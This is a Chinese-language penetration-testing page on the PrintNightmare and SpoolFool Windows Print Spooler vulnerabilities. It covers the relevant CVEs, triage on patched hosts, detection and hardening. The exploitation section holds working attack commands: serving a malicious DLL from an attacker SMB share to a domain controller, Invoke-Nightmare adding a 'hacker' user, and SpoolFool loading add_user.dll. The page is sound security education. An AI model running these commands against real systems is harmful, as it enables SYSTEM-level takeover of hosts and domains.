# <span class="translation-source-anchor" id="printnightmare-windows-print-spooler-rcelpe"></span>PrintNightmare（Windows 打印后台处理程序 RCE/LPE）

{{#include ../../banners/hacktricks-training.md}}

> PrintNightmare 是对 Windows **打印后台处理程序**服务中一系列漏洞的统称，这些漏洞允许以 **SYSTEM 身份执行任意代码**，并且当后台处理程序可通过 RPC 访问时， 还可在域控制器和文件服务器上实现**远程代码执行 (RCE)**。利用最广泛的 CVE 是 **CVE-2021-1675**（最初归类为 LPE）和 **CVE-2021-34527**（完整 RCE）。后续出现的 **CVE-2021-34481（“Point & Print”）** 和 **CVE-2022-21999（“SpoolFool”）** 等问题，证明攻击面远未完全封闭。

如果你要查找的是通过后台处理程序进行**身份验证强制 / 中继**，而不是**基于驱动程序的 RCE/LPE**，请参阅[这个关于滥用打印机强制的其他页面](printers-spooler-service-abuse.md)。本页重点介绍**以 SYSTEM 身份加载驱动程序 / DLL**。

关于单独的**表单枚举堆溢出**及其需要管理员权限和 `SeDebugPrivilege` 的进程内可达性限制， 请参阅[调用方声明的输出长度与向后打包的字符串](../../binary-exploitation/libc-heap/heap-overflow.md#caller-declared-output-length-shifting-backward-packed-strings)。<sup>[[5]](#references)</sup>

---

## <span class="translation-source-anchor" id="1-vulnerable-components--cves"></span>1. 易受攻击的组件与 CVE

| 年份 | CVE | 简称 | 利用原语 | 备注 |
|------|-----|------------|-----------|-------|
|2021|CVE-2021-1675|“PrintNightmare #1”|LPE|已在 2021 年 6 月累积更新中修补，但被 CVE-2021-34527 绕过|
|2021|CVE-2021-34527|“PrintNightmare”|RCE/LPE|`AddPrinterDriverEx` 允许经过身份验证的用户从远程共享加载驱动程序 DLL；2021 年 8 月之后，通常需要弱化 Point & Print 策略才能实现|
|2021|CVE-2021-34481|“指向和打印”|LPE|非管理员用户安装未签名驱动程序|
|2022|CVE-2022-21999|“SpoolFool”|本地权限提升（LPE）|任意目录创建 → DLL 植入——在安装 2021 年补丁后仍然有效|

它们全都滥用了 **MS-RPRN / MS-PAR RPC 方法**（`RpcAddPrinterDriver`、`RpcAddPrinterDriverEx`、`RpcAsyncAddPrinterDriver`）或利用了 **Point & Print** 内部的信任关系。

## <span class="translation-source-anchor" id="2-exploitation-techniques"></span>2. 利用技术

### <span class="translation-source-anchor" id="21-remote-domain-controller-compromise-cve-2021-34527"></span>2.1 远程攻陷域控制器（CVE-2021-34527）

经过身份验证但**没有特权**的域用户，可以通过以下方式在远程后台处理程序（通常是域控制器）上以 **NT AUTHORITY\SYSTEM** 身份运行任意 DLL：

```powershell
# 1. Host malicious driver DLL on a share the victim can reach
impacket-smbserver share ./evil_driver/ -smb2support

# 2. Use a PoC to call RpcAddPrinterDriverEx
python3 CVE-2021-1675.py victim_DC.domain.local  'DOMAIN/user:Password!' \
       -f \
       '\\attacker_IP\share\evil.dll'
```

常见的概念验证（PoC）包括 **CVE-2021-1675.py**（Python/Impacket）、**SharpPrintNightmare.exe**（C#），以及 Benjamin Delpy 在 **mimikatz** 中提供的 `misc::printnightmare / lsa::addsid` 模块。

### <span class="translation-source-anchor" id="22-local-privilege-escalation-any-supported-windows-2021-2024"></span>2.2 本地权限提升（任何受支持的 Windows 版本，2021—2024 年）

可以在**本地**调用同一 API，从 `C:\Windows\System32\spool\drivers\x64\3\` 加载驱动程序并获得 SYSTEM 权限：

```powershell
Import-Module .\Invoke-Nightmare.ps1
Invoke-Nightmare -NewUser hacker -NewPassword P@ssw0rd!
```

### <span class="translation-source-anchor" id="23-modern-triage-on-patched-hosts"></span>2.3 已修补主机上的现代化排查

在完全更新的主机上，公开的 PrintNightmare PoC 往往会失败，因为 Windows 现在默认**仅允许管理员**安装打印机驱动程序（自 2021 年 8 月 10 日起，`RestrictDriverInstallationToAdministrators=1`）。在向目标投放漏洞利用程序之前，先检查环境是否为旧版打印机部署回退了这项安全设置：<sup>[[3]](#references)</sup>

```cmd
reg query "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint"
```

通常最值得关注的两个弱配置值是：<sup>[[3]](#references)</sup>

- `RestrictDriverInstallationToAdministrators = 0`
- `NoWarningNoElevationOnInstall = 1`

在 Linux 上，运行 PoC 前，先快速确认目标是否开放了相关的打印 RPC 接口：

```bash
rpcdump.py @TARGET | egrep 'MS-RPRN|MS-PAR'
```

一些较新的公开工具还提供更安全的**检查/列出**流程，让你在发送 DLL 前进行确认：

```bash
python3 printnightmare.py -check 'DOMAIN/user:Password@TARGET'
python3 printnightmare.py -list  'DOMAIN/user:Password@TARGET'
```

> 如果低权限用户收到 `RPC_E_ACCESS_DENIED`（`0x8001011b`），通常说明你遇到的是 2021 年后默认的安全设置，而非传输故障。

> 在 Windows 11 22H2 及更高版本和较新的客户端版本中，远程打印默认使用 **基于 TCP 的 RPC**，而**基于命名管道的 RPC**（`\PIPE\spoolss`）处于禁用状态，除非显式重新启用。一些较旧的 PoC 和实验环境说明仍假设命名管道可访问。<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="24-package-point--print-abuse-on-patched-networks"></span>2.4 在“已修补”的网络中滥用 Package Point & Print

原始的 2021 年补丁发布后，许多企业环境仍因**策略配置而存在漏洞**，因为服务台或打印服务器工作流仍要求非管理员用户安装或更新驱动程序。实际操作中，攻击流程会变成：

- 如果完全禁用了安全提示，**传统的任意 DLL PrintNightmare** 仍是最直接的攻击途径。
- 如果启用了 `Only use Package Point and Print`，通常就需要转向**已签名的、支持程序包的驱动程序**路径，而不是直接投放原始 DLL。<sup>[[3]](#references)</sup>
- 2024 年的研究表明，**`Package Point and Print - Approved servers` 本身并不是可靠的信任边界**：如果攻击者能够欺骗或劫持某个获准打印服务器的名称解析，受害者仍可能被重定向到一个能够通过策略检查的恶意服务器。<sup>[[4]](#references)</sup>
- 即使将 UNC 加固与强制使用 SMB 上的 RPC 结合起来，也可能不够可靠，因为现代客户端可能会**回退到通过 TCP 进行 RPC**。<sup>[[4]](#references)</sup>

这就是为什么现代 PrintNightmare 式攻击往往更侧重于**滥用企业打印机部署策略**，而不是原封不动地重放最初的 2021 年 PoC。

### <span class="translation-source-anchor" id="25-spoolfool-cve-2022-21999--bypassing-2021-fixes"></span>2.5 SpoolFool (CVE-2022-21999) – 绕过 2021 年的修复

微软在 2021 年发布的补丁阻止了远程加载驱动程序，但**并未加固目录权限**。SpoolFool 滥用 `SpoolDirectory` 参数，在 `C:\Windows\System32\spool\drivers\` 下创建任意目录，放入有效载荷 DLL，并强制后台打印程序加载它：<sup>[[2]](#references)</sup>

```powershell
# Binary version (local exploit)
SpoolFool.exe -dll add_user.dll

# PowerShell wrapper
Import-Module .\SpoolFool.ps1 ; Invoke-SpoolFool -dll add_user.dll
```

> 在安装 2022 年 2 月更新之前，该漏洞可影响已安装所有补丁的 Windows 7 → Windows 11 和 Server 2012R2 → 2022<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="3-detection--hunting"></span>3. 检测与威胁搜寻

* **PrintService 日志** – 启用 *Microsoft-Windows-PrintService/Operational* 通道，并监视成功和失败尝试中的 **事件 ID 316**（添加/更新驱动程序，通常包含 DLL 名称）。同时结合 **事件 ID 808/811**，查找可疑的后台打印程序模块/驱动程序加载失败。
* **Sysmon** – 当父进程为 **spoolsv.exe** 时，监视 `C:\Windows\System32\spool\drivers\*` 中的 `Event ID 7`（映像加载）或 `11/23`（文件写入/删除）。
* **进程谱系** – 每当 **spoolsv.exe** 启动 `cmd.exe`、`rundll32.exe`、PowerShell 或任何意料之外的未签名子进程时发出警报。
* **网络遥测** – `spoolsv.exe` 从非预期位置获取 SMB 共享内容，或不应充当打印服务器的服务器产生异常打印机 RPC 流量，都是高价值线索。

## <span class="translation-source-anchor" id="4-mitigation--hardening"></span>4. 缓解与加固

1. **打补丁!** – 在每台安装了 Print Spooler 服务的 Windows 主机上应用最新的累积更新。
2. **在不需要后台打印程序的地方将其禁用**，尤其是在域控制器上：
   ```powershell
   Stop-Service Spooler -Force
   Set-Service Spooler -StartupType Disabled
   ```
3. **阻止远程连接**，同时允许本地打印 – 组策略：`Computer Configuration → Administrative Templates → Printers → Allow Print Spooler to accept client connections = Disabled`。
4. **将 Point & Print 限制为仅管理员可用**，设置如下：
   ```cmd
   reg add "HKLM\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint" \
           /v RestrictDriverInstallationToAdministrators /t REG_DWORD /d 1 /f
   ```
   Microsoft KB5005652 中的详细指南<sup>[[1]](#references)</sup>
5. 如果业务需求迫使你将 `RestrictDriverInstallationToAdministrators=0`，则应将其他所有打印机策略都视为**仅能提供部分缓解**。至少应优先使用**支持软件包的驱动程序**，启用**仅使用 Package Point and Print**，并将 **Package Point and Print - Approved servers** 限定为明确指定的林内打印服务器。<sup>[[3]](#references)</sup>
6. **不要为了修复失效的打印机映射而撤销打印机 RPC 隐私保护**。将 `RpcAuthnLevelPrivacyEnabled=0` 的环境，实际上撤销了为 **CVE-2021-1678** 添加的加固措施，在参与安全评估时通常值得格外审查。<sup>[[4]](#references)</sup>

---

## <span class="translation-source-anchor" id="5-related-research--tools"></span>5. 相关研究 / 工具

* [mimikatz `printnightmare`](https://github.com/gentilkiwi/mimikatz/tree/master/modules) 模块
* [`ly4k/PrintNightmare`](https://github.com/ly4k/PrintNightmare) – 标准的 Impacket 实现，提供 `-check`、`-list` 和 `-delete` 模式
* [`m8sec/CVE-2021-34527`](https://github.com/m8sec/CVE-2021-34527) – 封装工具，内置 SMB 投递功能，支持多目标，并提供 `MS-RPRN` / `MS-PAR` 两种模式
* SharpPrintNightmare（C#）/ Invoke-Nightmare（PowerShell）
* [`Concealed Position`](https://github.com/jacob-baines/concealed_position) – 通过打包即插即用（Point & Print）滥用自带的易受攻击打印机驱动程序
* SpoolFool 漏洞利用与分析文章
* 针对 SpoolFool 和其他后台打印程序漏洞的 0patch 微型补丁

如果你想通过后台打印程序**强制进行身份验证**，而不是加载驱动程序，请跳转到[打印机后台打印程序服务滥用](printers-spooler-service-abuse.md)。

---

## <span class="translation-source-anchor" id="references"></span>参考资料

- [1] [Microsoft – KB5005652：管理新的即插即用（Point & Print）默认驱动程序安装行为](https://support.microsoft.com/en-us/topic/kb5005652-manage-new-point-and-print-default-driver-installation-behavior-cve-2021-34481-873642bf-2634-49c5-a23b-6d8e9a302872)
- [2] [Oliver Lyak – SpoolFool：CVE-2022-21999](https://github.com/ly4k/SpoolFool)
- [3] [itm4n – 2024 年 PrintNightmare 实用指南](https://itm4n.github.io/printnightmare-exploitation/)
- [4] [itm4n – PrintNightmare 尚未结束](https://itm4n.github.io/printnightmare-not-over/)
- [5] [Alexandre Borges - 利用与逆向工程，第 11 期（完整研究 PDF）](https://exploitreversing.com/wp-content/uploads/2026/10/exploit_reversing_11.pdf)

{{#include ../../banners/hacktricks-training.md}}
